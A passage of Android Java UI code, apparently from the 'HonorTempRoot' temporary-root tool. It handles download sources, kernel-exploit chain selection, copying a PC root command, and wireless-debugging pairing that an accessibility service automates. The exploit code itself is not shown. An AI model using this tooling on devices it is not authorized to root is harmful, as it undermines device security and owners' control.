                    openDownloadUrl(Sources.giteeRepoUrl(MainActivity.this), "码云 Gitee 仓库");
                }
            });
            showCardDialog("UPDATE", tr("已是最新版本", "Up to date"),
                    "", content, "", tr("关闭", "Close"), holder, null, 0.55f);
        }
    }

    private void showSourceDialog() {
        final Dialog[] holder = new Dialog[1];
        LinearLayout content = new LinearLayout(this);
        content.setOrientation(LinearLayout.VERTICAL);
        int p = dp(16);
        content.setPadding(p, dp(4), p, dp(8));
        addCallout(content, tr(
                "选择「检查更新」和各类「下载」按钮使用的源，切换后立即生效。\n"
                        + "适用于：软件更新、设备镜像、适配运行时、运行软件下载（Shizuku / KernelSU / SukiSU 等）。\n"
                        + "码云 Gitee 需要先在 Gitee 创建本项目镜像仓库（默认 "
                        + Sources.DEFAULT_GITEE_REPO + "），仓库路径可在下方修改；\n"
                        + "国内加速镜像通过 ghproxy 等公开代理访问 GitHub。",
                "Pick the source for update checks and downloads. The Gitee mirror "
                        + "must exist first (default " + Sources.DEFAULT_GITEE_REPO
                        + "); its path can be changed below."),
                C_MUTED);
        final int cur = Sources.source(this);
        String[] labels = {
                "GitHub（直连）",
                "码云 Gitee（国内镜像仓库）",
                "国内加速镜像（ghproxy 代理 GitHub）"
        };
        for (int i = 0; i < labels.length; i++) {
            final int v = i;
            Button b = makeButton((i == cur ? "✓ " : "") + labels[i],
                    i == cur ? C_ACCENT : C_BTN, i == cur ? C_ACCENT_FG : C_TEXT);
            content.addView(b, dialogButtonParams());
            b.setOnClickListener(new View.OnClickListener() {
                public void onClick(View x) {
                    Sources.setSource(MainActivity.this, v);
                    if (holder[0] != null) holder[0].dismiss();
                    String label = Sources.sourceLabel(MainActivity.this);
                    Toast.makeText(MainActivity.this, "下载源：" + label,
                            Toast.LENGTH_SHORT).show();
                    append("[*] 下载源已切换为 " + label + "\n");
                }
            });
        }
        Button repo = makeButton(tr("Gitee 仓库：", "Gitee repo: ") + Sources.giteeRepo(this),
                C_BTN, C_TEXT);
        content.addView(repo, dialogButtonParams());
        repo.setOnClickListener(new View.OnClickListener() {
            public void onClick(View v) { showGiteeRepoDialog(); }
        });
        showCardDialog("SOURCE", tr("下载源", "Download source"),
                tr("当前：", "Current: ") + Sources.sourceLabel(this),
                content, "", tr("关闭", "Close"), holder, null, 0.66f);
    }

    private void showGiteeRepoDialog() {
        final Dialog[] holder = new Dialog[1];
        LinearLayout content = new LinearLayout(this);
        content.setOrientation(LinearLayout.VERTICAL);
        int p = dp(16);
        content.setPadding(p, dp(4), p, dp(8));
        addCallout(content, tr(
                "填写 Gitee 上的仓库路径，例如 用户名/HonorTempRoot。\n"
                        + "软件更新、设备资源和管理器下载的链接都会改用这个 Gitee 仓库/镜像。",
                "Enter the Gitee repository path, e.g. user/HonorTempRoot. "
                        + "Update, device-file and manager download links will use it."),
                C_MUTED);
        final EditText repo = addDialogField(content,
                tr("Gitee 仓库（用户名/仓库名）", "Gitee repo (owner/name)"),
                Sources.giteeRepo(this), "例如 LJ6776/HonorTempRoot",
                InputType.TYPE_CLASS_TEXT | InputType.TYPE_TEXT_VARIATION_URI);
        addFormButtons(content, holder, tr("保存", "Save"), new Runnable() {
            public void run() {
                String v = repo.getText().toString().trim();
                if (v.isEmpty() || !v.contains("/")) {
                    showMessageCard("SOURCE", tr("格式不正确", "Invalid format"),
                            tr("请填写 用户名/仓库名，例如 LJ6776/HonorTempRoot",
                                    "Use owner/name, e.g. LJ6776/HonorTempRoot"));
                    return;
                }
                Sources.setGiteeRepo(MainActivity.this, v);
                if (holder[0] != null) holder[0].dismiss();
                Toast.makeText(MainActivity.this,
                        "Gitee 仓库：" + Sources.giteeRepo(MainActivity.this),
                        Toast.LENGTH_SHORT).show();
            }
        });
        showCardDialog("SOURCE", tr("Gitee 仓库地址", "Gitee repository"), "",
                content, "", null, holder, null, 0.6f);
    }

    private void showAboutDialog() {
        final Dialog[] holder = new Dialog[1];
        LinearLayout content = new LinearLayout(this);
        content.setOrientation(LinearLayout.VERTICAL);
        int p = dp(16);
        content.setPadding(p, dp(4), p, dp(8));
        String patch = Build.VERSION.SECURITY_PATCH;
        if (patch == null || patch.isEmpty()) patch = "—";
        String buildDate = "—";
        try {
            buildDate = new SimpleDateFormat("yyyy-MM-dd", Locale.getDefault())
                    .format(new Date(Build.TIME));
        } catch (Throwable ignored) {}
        LinearLayout infoBox = new LinearLayout(this);
        infoBox.setOrientation(LinearLayout.VERTICAL);
        infoBox.setBackground(rounded(C_ROW, C_STROKE, 14));
        infoBox.setPadding(dp(12), dp(10), dp(12), dp(10));
        addPair(infoBox, tr("软件版本", "Version"), appVersionLabel(), C_TEXT);
        addPair(infoBox, tr("应用包名", "Package"), getPackageName(), C_TEXT);
        addPair(infoBox, tr("安全补丁", "Security patch"), patch, C_TEXT);
        addPair(infoBox, tr("系统构建", "System build"), buildDate, C_TEXT);
        addPair(infoBox, tr("下载源", "Download source"),
                Sources.sourceLabel(this), C_TEXT);
        content.addView(infoBox);
        addCallout(content, tr(
                "临时 root 仅当前开机有效，重启后失效。仅用于本人或已获明确授权的设备。",
                "Temporary root is valid for this boot only and is lost after reboot. "
                        + "Use only on your own or explicitly authorized devices."),
                C_MUTED);

        Button update = makeButton(tr("检查更新", "Check for updates"), C_BTN, C_TEXT);
        content.addView(update, dialogButtonParams());
        update.setOnClickListener(new View.OnClickListener() {
            public void onClick(View v) {
                checkForUpdate();
            }
        });

        Button source = makeButton(tr("换源：", "Download source: ")
                + Sources.sourceLabel(this), C_BTN, C_TEXT);
        content.addView(source, dialogButtonParams());
        source.setOnClickListener(new View.OnClickListener() {
            public void onClick(View v) { showSourceDialog(); }
        });

        Button github = makeButton(tr("项目主页（GitHub）", "Project home (GitHub)"),
                C_BTN, C_TEXT);
        content.addView(github, dialogButtonParams());
        github.setOnClickListener(new View.OnClickListener() {
            public void onClick(View v) {
                openDownloadUrl(Sources.githubRepoUrl(), "项目主页（GitHub）");
            }
        });

        Button gitee = makeButton(tr("项目主页（Gitee）", "Project home (Gitee)"),
                C_BTN, C_TEXT);
        content.addView(gitee, dialogButtonParams());
        gitee.setOnClickListener(new View.OnClickListener() {
            public void onClick(View v) {
                openDownloadUrl(Sources.giteeRepoUrl(MainActivity.this), "项目主页（Gitee）");
            }
        });

        showCardDialog("ABOUT", tr("关于本软件", "About this app"),
                "HonorTempRoot", content, "", tr("关闭", "Close"),
                holder, null, 0.60f);
    }

    private void showUsbHelpDialog() {
        final Dialog[] holder = new Dialog[1];
        LinearLayout content = new LinearLayout(this);
        content.setOrientation(LinearLayout.VERTICAL);
        int p = dp(16);
        content.setPadding(p, dp(4), p, dp(8));
        addStepRow(content, "1", tr("连接手机与电脑", "Connect phone and computer"),
                tr("手机打开 USB 调试，并允许电脑调试",
                        "Enable USB debugging and allow this computer"));
        addStepRow(content, "2", tr("准备 adb", "Prepare adb"),
                tr("电脑执行 adb devices，能看到设备即可",
                        "Run adb devices on the PC and confirm the device is listed"));
        addStepRow(content, "3", tr("复制并运行", "Copy and run"),
                tr("关闭本窗口后，用页面上的「复制 Windows 命令」或"
                                + "「复制 Linux/macOS 命令」复制命令并运行",
                        "Close this window, then use “2. Copy Windows command” or "
                                + "“Copy Linux/macOS command” on the main screen."));
        addCallout(content, tr(
                "命令会自动从手机拉取电脑端提权包。脚本会先识别机型/内核，"
                        + "只允许选择当前内核支持的漏洞链（99491 / 98260 / 53361 / 143204 / 43499）；"
                        + "不带参数运行时还会显示当前内核支持的漏洞链与已安装管理器菜单。"
                        + "要求：电脑已安装 adb、手机已安装所选管理器；"
                        + "同一开机周期只能执行一次；开机超过 15 分钟需要重启；"
                        + "失败后也请重启并等待 5 分钟。",
                "The command pulls the PC package from the phone. The script detects the "
                        + "model/kernel first and only allows a chain supported by this kernel "
                        + "(99491/98260/53361/143204/43499); with no arguments it also shows "
                        + "the supported chains and installed-manager menu. Requirements: "
                        + "adb on the PC and the selected manager "
                        + "on the phone. Only one attempt per boot; reboot if uptime exceeds "
                        + "15 minutes; after failure reboot and wait 5 minutes."),
                C_WARN);
        showCardDialog("USB DEBUG", tr("USB 调试", "USB debugging"),
                tr("当前漏洞链：", "Chain: ") + cveIdForChain(selectedChain),
                content, "", tr("关闭", "Close"), holder, null, 0.70f);
    }

    private void copyUsbCommand(final boolean windows) {
        if (!targetKernelRelease.equals(currentKernel())) {
            setStatus("状态：所选内核与当前设备内核不一致", "#D88F8F");
            showMessageCard("USB", tr("内核版本不一致", "Kernel mismatch"),
                    tr("所选目标：", "Selected target: ") + targetModelName + " / "
                            + kernelVersionForRelease(targetKernelRelease)
                            + "\n\n" + tr("当前设备内核：", "Current kernel: ") + currentKernel()
                            + "\n\n" + tr("提权必须使用当前设备实际运行的内核版本。",
                            "Rooting must use the kernel version actually running on this device."));
            return;
        }
        if (!supportsKernel(selectedChain, currentKernel())) {
            String chainName = cveIdForChain(selectedChain);
            setStatus("状态：当前内核未匹配所选漏洞链", "#D88F8F");
            showMessageCard("USB", tr("当前内核未适配", "Kernel not supported"),
                    chainName + " " + tr("只支持内核版本：", "supports kernel versions: ")
                            + supportedKernelVersionsForChain(selectedChain)
                            + "\n\n" + tr("当前设备内核：", "Current kernel: ") + currentKernel());
            return;
        }
        if ((CHAIN_98260.equals(selectedChain) || CHAIN_53361.equals(selectedChain)
                || CHAIN_43499.equals(selectedChain)) && !isKernelSuReady()) {
            String chainName = cveIdForChain(selectedChain);
            setStatus("状态：" + chainName + " 需要 KernelSU 官方管理器", "#D88F8F");
            showMessageCard("USB", tr("此漏洞链需要 KernelSU", "KernelSU required"),
                    chainName + " " + tr("当前只支持 KernelSU 官方管理器。", 
                    "requires official KernelSU.") + "\n\n"
                            + tr("请先在「临时 root 管理工具」里选择 KernelSU。",
                            "Select KernelSU in Temporary root manager first."));
            return;
        }
        final String token = pcManagerToken();
        final String chain = pcChainToken();
        final String chainId = cveIdForChain(selectedChain);
        final String cmd = windows
                ? PcToolkit.windowsCommand(token, chain)
                : PcToolkit.unixCommand(token, chain);
        final String label = windows ? "Windows" : "Linux/macOS";
        ClipboardManager cm = (ClipboardManager) getSystemService(CLIPBOARD_SERVICE);
        if (cm != null) {
            cm.setPrimaryClip(ClipData.newPlainText("USB root command", cmd));
        }
        append("[*] 已复制 " + label + " 的 USB 提权命令（" + chainId + "）\n");
        Toast.makeText(MainActivity.this,
                label + " 电脑命令已复制（" + chainId + "），正在准备提权包",
                Toast.LENGTH_LONG).show();
        setStatus("状态：命令已复制，正在生成电脑端提权包…", "#D8B36C");
        new Thread(new Runnable() {
            public void run() {
                try {
                    synchronized (PcToolkit.class) {
                        PcToolkit.buildZip(MainActivity.this);
                    }
                    ui.post(new Runnable() {
                        public void run() {
                            append("[*] 电脑端提权包已生成\n");
                            setStatus("状态：USB 调试命令已复制，请在电脑终端运行", "#A8D5BA");
                        }
                    });
                } catch (Throwable t) {
                    final String err = t.toString();
                    ui.post(new Runnable() {
                        public void run() {
                            append("[-] 生成电脑端提权包失败: " + err + "\n");
                            setStatus("状态：生成电脑端提权包失败", "#D88F8F");
                            showMessageCard("USB", tr("生成失败", "Generation failed"),
                                    tr("无法生成电脑端提权包：", 
                                    "Cannot generate the PC root package: ") + err);
                        }
                    });
                }
            }
        }).start();
    }

    private void showPairMethodDialog() {
        final Dialog[] holder = new Dialog[1];
        LinearLayout content = new LinearLayout(this);
        content.setOrientation(LinearLayout.VERTICAL);
        int p = dp(16);
        content.setPadding(p, dp(4), p, dp(8));
        SharedPreferences spWireless = getSharedPreferences("temp_root", Context.MODE_PRIVATE);
        boolean paired = hasSavedWirelessPairing(spWireless);
        if (LocalAdb.isConnected()) {
            addCallout(content, tr(
                    "无线调试已连接，可直接开始提权；重新配对仅在通道断开时需要。",
                    "Wireless debugging is connected; you can start rooting. "
                            + "Re-pair only if the channel drops."), C_ACCENT);
        }
        addCallout(content, tr(
                paired
                        ? "检测到已有无线配对记录：自动/手动都会自动关闭→打开无线调试开关，"
                        + "让连接端口显示后再连接，不需要配对码。"
                        : "未检测到保存的配对记录：首次配对请用「自动配对」或「手动输入 IP/端口/配对码」；"
                        + "如果系统无线调试里已经有配对设备，也可以直接试「手动配对」。",
                paired
                        ? "Saved pairing found: both auto and manual will cycle the Wireless "
                        + "debugging switch off/on to show the connection port, then connect "
                        + "without a pairing code."
                        : "No saved pairing found: for the first pairing use Auto or manual "
                        + "IP/port/code input. If the system already has a paired device, "
                        + "Manual may connect by cycling the switch."), C_MUTED);
        addSelectorRow(content, false,
                tr("1. 自动配对 / 连接", "1. Auto pair / connect"),
                tr(paired
                                ? "已配对：自动开关无线调试、读取端口并连接"
                                : "无障碍读取系统配对页，配对后自动开关无线调试并连接",
                        paired
                                ? "Paired: auto-cycle Wireless debugging, read the connection port, then connect"
                                : "Accessibility reads the system pairing page, pairs, then cycles "
                                + "Wireless debugging and connects"),
                C_ACCENT, null, C_MUTED, "",
                new View.OnClickListener() {
                    public void onClick(View v) {
                        if (holder[0] != null) holder[0].dismiss();
                        if (hasSavedWirelessPairing(getSharedPreferences(
                                "temp_root", Context.MODE_PRIVATE))
                                || LocalAdb.isConnected()) {
                            startPairedReconnect(true);
                        } else {
                            startOneClickPairing();
                        }
                    }
                });
        addSelectorRow(content, false,
                tr("2. 手动配对（开关无线调试）", "2. Manual (cycle Wireless debugging)"),
                tr("自动关闭→打开无线调试开关，获取连接端口后直接连接；适用于已有配对记录，无需配对码",
                        "Cycle Wireless debugging off/on, read the connection port and connect; "
                                + "for an existing pairing record, no code"),
                C_MUTED, null, C_MUTED, "",
                new View.OnClickListener() {
                    public void onClick(View v) {
                        if (holder[0] != null) holder[0].dismiss();
                        startPairedReconnect(true);
                    }
                });
        addSelectorRow(content, false,
                tr("3. 手动输入 IP / 端口 / 配对码",
                        "3. Enter IP / port / code manually"),
                tr("在系统配对弹窗查看 IP、配对端口和 6 位配对码，自己在 APP 内填写；"
                        + "已配对时配对码可留空，端口填连接端口",
                        "Enter IP, pairing port and 6-digit code from the system pairing dialog; "
                                + "when already paired leave the code empty and enter the "
                                + "connection port"),
                C_MUTED, null, C_MUTED, "",
                new View.OnClickListener() {
                    public void onClick(View v) {
                        if (holder[0] != null) holder[0].dismiss();
                        showPairDialog();
                    }
                });
        addNote(content, tr(
                "自动方式失败时，可在日志里按提示重试；配对码页面请保持在前台。",
                "If the automatic methods fail, retry as prompted in the log; keep "
                        + "the system pairing page in the foreground."));
        showChoiceDialog("WIRELESS", tr("开启配对 / 连接", "Start pairing / connect"),
                tr(paired ? "检测到已配对记录" : "检测到首次配对",
                        paired ? "Saved pairing detected" : "First-time pairing detected"),
                content, tr("取消", "Cancel"), holder, null);
    }

    private boolean hasSavedWirelessPairing(SharedPreferences sp) {
        if (sp.getLong("pair_last_success_time", 0) > 0) return true;
        try {
            int port = Integer.parseInt(sp.getString("adb_connect_port", "-1"));
            return port >= 1024 && port <= 65535;
        } catch (Throwable ignored) {
            return false;
        }
    }

    /** Already-paired reconnect: skip pairing code, open Wireless debugging and
     *  let the accessibility service cycle the switch once to reveal the port. */
    private void startPairedReconnect() {
        startPairedReconnect(false);
    }

    private void startPairedReconnect(boolean forceRefresh) {
        SharedPreferences sp = getSharedPreferences("temp_root", Context.MODE_PRIVATE);
        if (Shell.isAdb() && LocalAdb.isConnected() && !forceRefresh) {
            append("[*] 无线调试已连接，无需重复配对\n");
            setStatus("状态：无线调试已连接，可以提权", "#A8D5BA");
            return;
        }
        if (!isPairingA11yBound()) {
            append("[!] 自动关闭/打开无线调试开关需要无障碍服务「无线调试一键配对」，当前未开启\n");
            append("[!] 正在打开无障碍设置；开启后返回 APP 会自动继续（受限设置需先允许受限设置）\n");
            sp.edit().putBoolean("pair_auto_enable_pending", true).apply();
            setStatus("状态：请开启无障碍服务「无线调试一键配对」", "#D8B36C");
            Toast.makeText(this,
                    "请开启无障碍服务「无线调试一键配对」，返回后自动继续",
                    Toast.LENGTH_LONG).show();
            try {
                startActivity(new Intent(Settings.ACTION_ACCESSIBILITY_SETTINGS));
            } catch (Throwable t) {
                append("[-] 无法打开无障碍设置: " + t + "\n");
            }
            return;
        }
        if (Shell.isAdb() && LocalAdb.isConnected() && forceRefresh) {
            append("[*] 按要求先断开当前连接，自动关闭→打开无线调试开关刷新端口后再重连\n");
            try { LocalAdb.disconnect(); } catch (Throwable ignored) {}
        }
        stopPairDiscovery();
        String pairedIp = sp.getString("adb_host", "");
        String currentIp = currentWifiIPv4();
        if (currentIp == null || currentIp.isEmpty()) currentIp = "127.0.0.1";
        if (!pairedIp.isEmpty() && !pairedIp.equals(currentIp)) {
            append("[*] 已配对 IP 变化: " + pairedIp + " → " + currentIp + "，将获取新 IP 并读取连接端口\n");
        } else if (!pairedIp.isEmpty()) {
            append("[*] 已配对 IP 未变 (" + currentIp + ")，只读取连接端口\n");
        } else {
            append("[*] 未记录已配对 IP，使用当前 IP " + currentIp + " 读取连接端口\n");
        }
        if (!currentIp.equals(pairedIp)) {
            sp.edit().putString("adb_host", currentIp).apply();
        }
        sp.edit()
                .putBoolean("pair_auto_armed", false)
                .putBoolean("pair_manual_nav", false)
                .putBoolean("pair_prompt_pending", false)
                .putBoolean("connect_port_auto_armed", true)
                .putLong("connect_port_auto_armed_time", System.currentTimeMillis())
                .putBoolean("connect_force_toggle", true)
                .apply();
        append("[*] 已配对模式：跳过配对码，正在打开无线调试页并自动关闭→打开无线调试开关，"
                + "让连接端口显示后读取…\n");
        setStatus("状态：正在自动关开无线调试开关，获取连接端口…", "#D8B36C");
        openDeveloperOptions();
        Toast.makeText(this,
                "正在自动关闭/打开无线调试开关以显示端口",
                Toast.LENGTH_LONG).show();
    }

    private void startOneClickPairing() {
        SharedPreferences sp = getSharedPreferences("temp_root", Context.MODE_PRIVATE);
        if (sp.getBoolean("connect_port_auto_armed", false)
                && isPairingA11yBound()) {
            append("[*] 配对已完成，正在自动读取连接端口并连接…\n");
            Toast.makeText(this,
                    "配对已完成，正在连接；请停留在系统无线调试页面",
                    Toast.LENGTH_LONG).show();
            return;
        }
        if (Shell.isAdb() && LocalAdb.isConnected()) {
            append("[*] 无线调试已连接，无需重复配对\n");
            setStatus("状态：无线调试已连接，可以提权", "#A8D5BA");
            Toast.makeText(this,
                    "无线调试已连接，无需重复配对；可直接开始提权",
                    Toast.LENGTH_LONG).show();
            return;
        }
        if (hasSavedWirelessPairing(sp)) {
            append("[*] 检测到已配对记录：跳过配对码，改为自动关开无线调试开关读取连接端口\n");
            startPairedReconnect();
            return;
        }
        long now = System.currentTimeMillis();
        if (!isPairingAccessibilityEnabled()) {
            sp.edit()
                    .putBoolean("pair_auto_enable_pending", true)
                    .putBoolean("pair_auto_armed", true)
                    .putLong("pair_auto_armed_time", now)
                    .apply();
            append("[!] 请先在无障碍设置中开启「无线调试一键配对」\n");
            append("[!] 如果系统提示“受限设置”，请到 应用信息 → 右上角 ⋮ → 允许受限设置\n");
            Toast.makeText(this,
                    "请开启无障碍服务「无线调试一键配对」，返回后自动继续",
                    Toast.LENGTH_LONG).show();
            try {
                startActivity(new Intent(Settings.ACTION_ACCESSIBILITY_SETTINGS));
            } catch (Throwable t) {
                append("[-] 无法打开无障碍设置: " + t + "\n");
            }
            return;
        }
        sp.edit()
                .putBoolean("pair_auto_enable_pending", false)
                .putBoolean("pair_auto_armed", true)
                .putLong("pair_auto_armed_time", now)
                .putBoolean("pair_prompt_pending", false)
                .apply();
        append("[*] 一键配对已准备：正在打开无线调试页面并自动配对\n");
        sp.edit().remove("adb_pair_port").putString("adb_host", "").apply();
        openDeveloperOptions();
        Toast.makeText(this,
                "请进入 无线调试 → 使用配对码配对设备；打开页面后会自动完成配对",
                Toast.LENGTH_LONG).show();
    }

    private void openDeveloperOptions() {
        // Try the wireless-debugging page first; the accessibility service can
        // auto-tap "使用配对码配对设备" once that page is in the foreground.
        try {
            startActivity(new Intent("android.settings.WIRELESS_DEBUGGING_SETTINGS"));
            return;
        } catch (Throwable ignored) {}
        try {
            startActivity(new Intent(Settings.ACTION_APPLICATION_DEVELOPMENT_SETTINGS));
        } catch (Throwable t) {
            try {
                startActivity(new Intent(Settings.ACTION_SETTINGS));
            } catch (Throwable ignored) {}
        }
    }

    private void startNotificationPairing() {
        if (Build.VERSION.SDK_INT >= 33
                && checkSelfPermission(Manifest.permission.POST_NOTIFICATIONS)
                != PackageManager.PERMISSION_GRANTED) {
            pendingStartPair = true;
            requestPermissions(new String[]{Manifest.permission.POST_NOTIFICATIONS}, REQ_NOTIF);
            return;
        }
        NotificationManager nm = getSystemService(NotificationManager.class);
        if (nm != null) {
            NotificationChannel ch = nm.getNotificationChannel(PairNotifier.channelId());
            boolean blocked = !nm.areNotificationsEnabled()
                    || (ch != null && ch.getImportance() == NotificationManager.IMPORTANCE_NONE);
            if (blocked) {
                append("[!] 通知或通知渠道被关闭，通知栏不会显示配对码输入\n");
                showNotificationSettingsDialog();
                return;
            }
        }
        // A pairing port from an earlier dialog is dead once that dialog
        // closed; clear it so pairing waits for a freshly discovered port.
        SharedPreferences sp = getSharedPreferences("temp_root", Context.MODE_PRIVATE);
        sp.edit()
                .remove("adb_pair_port")
                .remove("pair_page_time")
                .putString("adb_host", "")
                .putBoolean("pair_prompt_pending", false)
                .putBoolean("pair_auto_armed", false)
                // Let the accessibility service navigate: developer options →
                // Wireless debugging → "使用配对码配对设备" dialog, but do NOT
                // auto-read/auto-pair (the user types the code in the notification).
                .putBoolean("pair_manual_nav", true)
                .putLong("pair_manual_nav_time", System.currentTimeMillis())
                .apply();
        append("[*] 通知栏配对：正在打开无线调试页面并自动点开“使用配对码配对设备”\n");
        append("[*] 配对码页面出现后，展开通知点「输入配对码」，填入 6 位配对码即可\n");
        // Post the code-input notification and open the system page; discovery
        // fills in the pairing port while the dialog is being opened.
        beginPairDiscovery();
        PairNotifier.postCodeRequest(this);
        openDeveloperOptions();
    }

    @Override
    public void onRequestPermissionsResult(int requestCode, String[] permissions,
                                           int[] grantResults) {
        super.onRequestPermissionsResult(requestCode, permissions, grantResults);
        if (requestCode != REQ_NOTIF || !pendingStartPair) return;
        pendingStartPair = false;
        if (grantResults.length > 0
                && grantResults[0] == PackageManager.PERMISSION_GRANTED) {
            startNotificationPairing();
        } else {
            append("[-] 没有通知权限，无法在通知栏显示配对码输入\n");
            showNotificationSettingsDialog();
        }
    }

    private void showNotificationSettingsDialog() {
        final Dialog[] holder = new Dialog[1];
        LinearLayout content = new LinearLayout(this);
        content.setOrientation(LinearLayout.VERTICAL);
        int p = dp(16);
        content.setPadding(p, dp(4), p, dp(8));
        addCallout(content, tr(
                "通知栏输入配对码需要允许本 APP 发送通知，并保持“无线调试配对”通知渠道开启。",
                "Entering the code from the notification needs notifications and the "
                        + "\"无线调试配对\" channel enabled for this app."), C_WARN);
        addSelectorRow(content, false,
                tr("打开通知设置", "Open notification settings"),
                tr("允许通知后重新选择自动发现", "Allow notifications, then retry"),
                C_MUTED, null, C_MUTED, "",
                new View.OnClickListener() {
                    public void onClick(View v) {
                        if (holder[0] != null) holder[0].dismiss();
                        try {
                            Intent settings = new Intent(
                                    Settings.ACTION_APP_NOTIFICATION_SETTINGS);
                            settings.putExtra(Settings.EXTRA_APP_PACKAGE, getPackageName());
                            settings.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
                            startActivity(settings);
                        } catch (Throwable t) {
                            append("[-] 无法打开通知设置: " + t + "\n");
                        }
                    }
                });
        addSelectorRow(content, false,
                tr("改用 APP 内输入", "Use in-app input instead"),
                tr("会离开系统配对页面，配对端口可能失效",
                        "Leaving the system pairing page may close its port"),
                C_WARN, null, C_MUTED, "",
                new View.OnClickListener() {
                    public void onClick(View v) {
                        if (holder[0] != null) holder[0].dismiss();
                        showPairDialog();
                    }
                });
        showChoiceDialog("WIRELESS", tr("通知未开启", "Notifications unavailable"),
                tr("通知栏输入配对码", "Pairing code from notification"),
                content, tr("取消", "Cancel"), holder, null);
    }

    @Override
    protected void onActivityResult(int requestCode, int resultCode, Intent data) {
        super.onActivityResult(requestCode, resultCode, data);
        if (requestCode == REQ_BOOT_IMG) {
            if (resultCode == RESULT_OK && data != null && data.getData() != null) {
                startSelfAdaptFromLocalBoot(data.getData());
            }
            return;
        }
        if (requestCode != REQ_LOG_DIR || resultCode != RESULT_OK
                || data == null || data.getData() == null) return;
        Uri uri = data.getData();
        try {
            getContentResolver().takePersistableUriPermission(uri,
                    Intent.FLAG_GRANT_READ_URI_PERMISSION
                            | Intent.FLAG_GRANT_WRITE_URI_PERMISSION);
        } catch (Throwable ignored) {}
        getSharedPreferences("temp_root", Context.MODE_PRIVATE).edit()
                .putString("log_tree_uri", uri.toString())
                .putString("log_location", "custom")
                .apply();
        updateSettingsLogPath();
        saveLogFile("custom");
    }

    private void beginPairDiscovery() {
        if (!LocalAdb.init(this)) {
            append("[-] ADB 组件初始化失败\n");
            setStatus("状态：ADB 组件初始化失败", "#D88F8F");
            return;
        }
        if (nsdManager == null) {
            nsdManager = (NsdManager) getSystemService(Context.NSD_SERVICE);
        }
        if (nsdManager == null) {
            append("[-] 系统不支持 mDNS 服务发现\n");
            setStatus("状态：系统不支持自动发现，请使用手动配对", "#D88F8F");
            return;
        }
        stopPairDiscovery();
        stopConnectDiscovery();
        acquireMulticastLock();
        getSharedPreferences("temp_root", Context.MODE_PRIVATE).edit()
                .remove("adb_host")
                .remove("adb_pair_port")
                .remove("pair_page_time")
                .apply();
        PairNotifier.cancelAll(this);
        append("[*] 正在搜索无线调试配对服务…\n");
        setStatus("状态：正在打开无线调试页面，配对码页面出现后在通知栏输入", "#D8B36C");
        Toast.makeText(this,
                "配对码页面出现后，在通知栏点「输入配对码」填入 6 位配对码",
                Toast.LENGTH_LONG).show();

        pairDiscovery = new NsdManager.DiscoveryListener() {
            public void onStartDiscoveryFailed(String serviceType, int errorCode) {
                append("[-] 启动 mDNS 失败: " + errorCode + "\n");
                setStatus("状态：配对服务搜索失败，请使用手动配对", "#D88F8F");
                pairDiscovery = null;
                pairDiscoveryRunning = false;
            }

            public void onStopDiscoveryFailed(String serviceType, int errorCode) {
                append("[-] 停止 mDNS 失败: " + errorCode + "\n");
            }

            public void onDiscoveryStarted(String serviceType) {
                pairDiscoveryRunning = true;
            }

            public void onDiscoveryStopped(String serviceType) {
                pairDiscoveryRunning = false;
            }

            public void onServiceFound(NsdServiceInfo serviceInfo) {
                if (!pairDiscoveryRunning) return;
                try {
                    nsdManager.resolveService(serviceInfo, new NsdManager.ResolveListener() {
                        public void onResolveFailed(NsdServiceInfo info, int errorCode) {
                            append("[-] 解析配对服务失败: " + errorCode + "\n");
                        }

                        public void onServiceResolved(NsdServiceInfo info) {
                            if (!pairDiscoveryRunning) return;
                            String host = "";
                            try {
                                if (info.getHost() != null) host = info.getHost().getHostAddress();
                            } catch (Throwable ignored) {}
                            int port = info.getPort();
                            if (host == null || host.isEmpty() || port <= 0) return;
                            String reachableHost = firstReachableHost(host, port);
                            if (reachableHost == null) {
                                append("[-] 忽略不可达的配对服务 " + host + ":" + port + "\n");
                                return;
                            }
                            pairDiscoveryRunning = false;
                            stopPairDiscovery();
                            handlePairingService(info, reachableHost);
                        }
                    });
                } catch (Throwable t) {
                    append("[-] 解析配对服务异常: " + t + "\n");
                }
            }

            public void onServiceLost(NsdServiceInfo serviceInfo) {
            }
        };
        pairDiscoveryRunning = true;
        try {
            nsdManager.discoverServices(NSD_PAIR_TYPE, NsdManager.PROTOCOL_DNS_SD, pairDiscovery);
        } catch (Throwable t) {
            append("[-] 启动 mDNS 异常: " + t + "\n");
            setStatus("状态：配对服务搜索失败，请使用手动配对", "#D88F8F");
            stopPairDiscovery();
            return;
        }
        pairDiscoveryTimeout = new Runnable() {
            public void run() {
                if (pairDiscoveryRunning) {
                    stopPairDiscovery();
                    append("[-] 等待配对服务超时\n");
                    setStatus("状态：等待配对服务超时，请重试", "#D88F8F");
                }
            }
        };
        ui.postDelayed(pairDiscoveryTimeout, 120000L);
    }

    private static boolean tcpReachable(String host, int port) {
        Socket socket = new Socket();
        try {
            socket.connect(new InetSocketAddress(host, port), 1200);
            return true;
        } catch (Throwable t) {
            return false;
        } finally {
            try { socket.close(); } catch (Throwable ignored) {}
        }
    }

    /**
     * MagicOS/HyperOS/OxygenOS may bind the pairing daemon to the interface IP instead of
     * loopback. Try the advertised address first, then loopback at the same port.
     */
    private static String firstReachableHost(String host, int port) {
        if (tcpReachable(host, port)) return host;
        if (tcpReachable("127.0.0.1", port)) return "127.0.0.1";
        if (tcpReachable("::1", port)) return "::1";
        return null;
    }

    private void stopPairDiscovery() {
        releaseMulticastLock();
        if (pairDiscoveryTimeout != null) {
            ui.removeCallbacks(pairDiscoveryTimeout);
            pairDiscoveryTimeout = null;
        }
        if (nsdManager != null && pairDiscovery != null) {
            try { nsdManager.stopServiceDiscovery(pairDiscovery); } catch (Throwable ignored) {}
        }
        pairDiscovery = null;
        pairDiscoveryRunning = false;
    }

    private void handlePairingService(NsdServiceInfo info, String host) {
        int port = info.getPort();
        if (host == null || host.isEmpty() || port <= 0) {
            append("[-] 配对服务地址无效\n");
            setStatus("状态：配对服务地址无效，请重试", "#D88F8F");
            return;
        }
        SharedPreferences sp = getSharedPreferences("temp_root", Context.MODE_PRIVATE);
        boolean manualPage = sp.getBoolean("pair_manual_nav", false) && isPairingA11yBound();
        if (manualPage) {
            // With an existing paired-device record, tapping "配对码生成"
            // may rotate the pairing IP/port.  The page shown by the system
            // is authoritative; do not let an older mDNS resolve win.
            sp.edit().remove("adb_host").remove("adb_pair_port")
                    .remove("pair_page_time").apply();
            append("[*] 找到配对服务 " + host + ":" + port
                    + "；通知栏配对将以当前系统配对码页面显示的 IP/端口为准\n");
        } else {
            sp.edit()
                    .putString("adb_host", host)
